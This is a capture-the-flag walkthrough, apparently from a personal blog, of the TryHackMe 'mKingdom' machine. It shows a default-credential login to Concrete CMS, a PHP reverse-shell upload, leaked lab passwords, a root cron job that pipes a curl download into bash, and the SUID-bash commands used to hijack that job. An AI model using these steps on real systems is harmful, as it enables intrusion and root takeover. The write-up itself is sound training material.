---
title: "TryHackMe mKingdom Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-08-28 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,mKingdom,Walkthrough,Linux]
image :
    path : /assets/img/mkingdom/banner.png
---

- mKingdom is a Linux Easy level machine on TryHackMe , though it hides a lot of rabbit holes . we get in through a Concrete CMS install with default creds and an authenticated file upload RCE , pivot across users with leaked database creds , and finish by hijacking a root cron job that pulls a script over HTTP .

| Name       | mKingdom  |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the web server is not on the usual port , nmap shows it running on port 85 .

```bash
nmap -sC -sV -p- 10.10.30.83 --min-rate=700
```

```
85/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-title: 0H N0! PWN3D 4G4IN
```

- directory brute forcing with feroxbuster walked me through `/app` to `/app/castle` , which turned out to be a Concrete CMS install .

```bash
feroxbuster -u http://10.10.30.83:85/
```

- the login page sat behind `/app/castle/index.php/login` , and wappalyzer confirmed Concrete CMS 8.5.2 , a version with a known authenticated RCE .

![](/assets/img/mkingdom/20240721184859.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- before reaching for the exploit i tried a handful of default passwords on the admin login , and `admin:Password1` got me straight in .

- the Concrete CMS 8.5.2 RCE works by allowing the `.php` extension in the file manager settings , then uploading a PHP file . so i allowed PHP uploads , grabbed a pentestmonkey reverse shell from revshells , uploaded it , started my listener and clicked the file URL .

![](/assets/img/mkingdom/20240721190451.png)

![](/assets/img/mkingdom/20240721190745.png)

- that gave me a shell as `www-data` .

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- running linpeas , the config file for the CMS leaked a MySQL password , and MySQL root was reachable with no password .

```php
'database' => 'mKingdom',
'password' => 'toadisthebest',
```

- digging through the databases i pulled user hashes , cracked toad's hash , and found a base64 `PWD_token` in toad's `.mysql_history` that decoded into mario's password . that let me move up to the `mario` user .

```
PWD_token=aWthVGVOVEFOdEVTCg==
```

![](/assets/img/mkingdom/20240721200023.png)

- the final step needed process monitoring , so i uploaded pspy and watched what root was doing . a root cron job was curling a script from `mkingdom.thm` over HTTP and piping it straight into bash .

```
CMD: UID=0  | /bin/sh -c curl mkingdom.thm:85/app/castle/application/counter.sh | bash >> /var/log/up.log
```

- that is trivially hijackable . i repointed `mkingdom.thm` to my own IP in `/etc/hosts` , recreated the same directory path on my web server , and served a malicious `counter.sh` that makes a SUID copy of bash .

```bash
sudo cp /bin/bash /tmp/vold; sudo chmod u+s /tmp/vold
```

- when the root cron fired , it fetched my script and ran it as root , leaving me a SUID bash to spawn a root shell .

```bash
/tmp/vold -p
```

![](/assets/img/mkingdom/20240721214725.png)

- from there i read both flags . mKingdom is a long box with a lot of distractions , but the real line is clean : Concrete CMS default creds and upload RCE , a leaked DB password chain across users , and a hijacked root cron that trusts an HTTP download .

```bash
# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
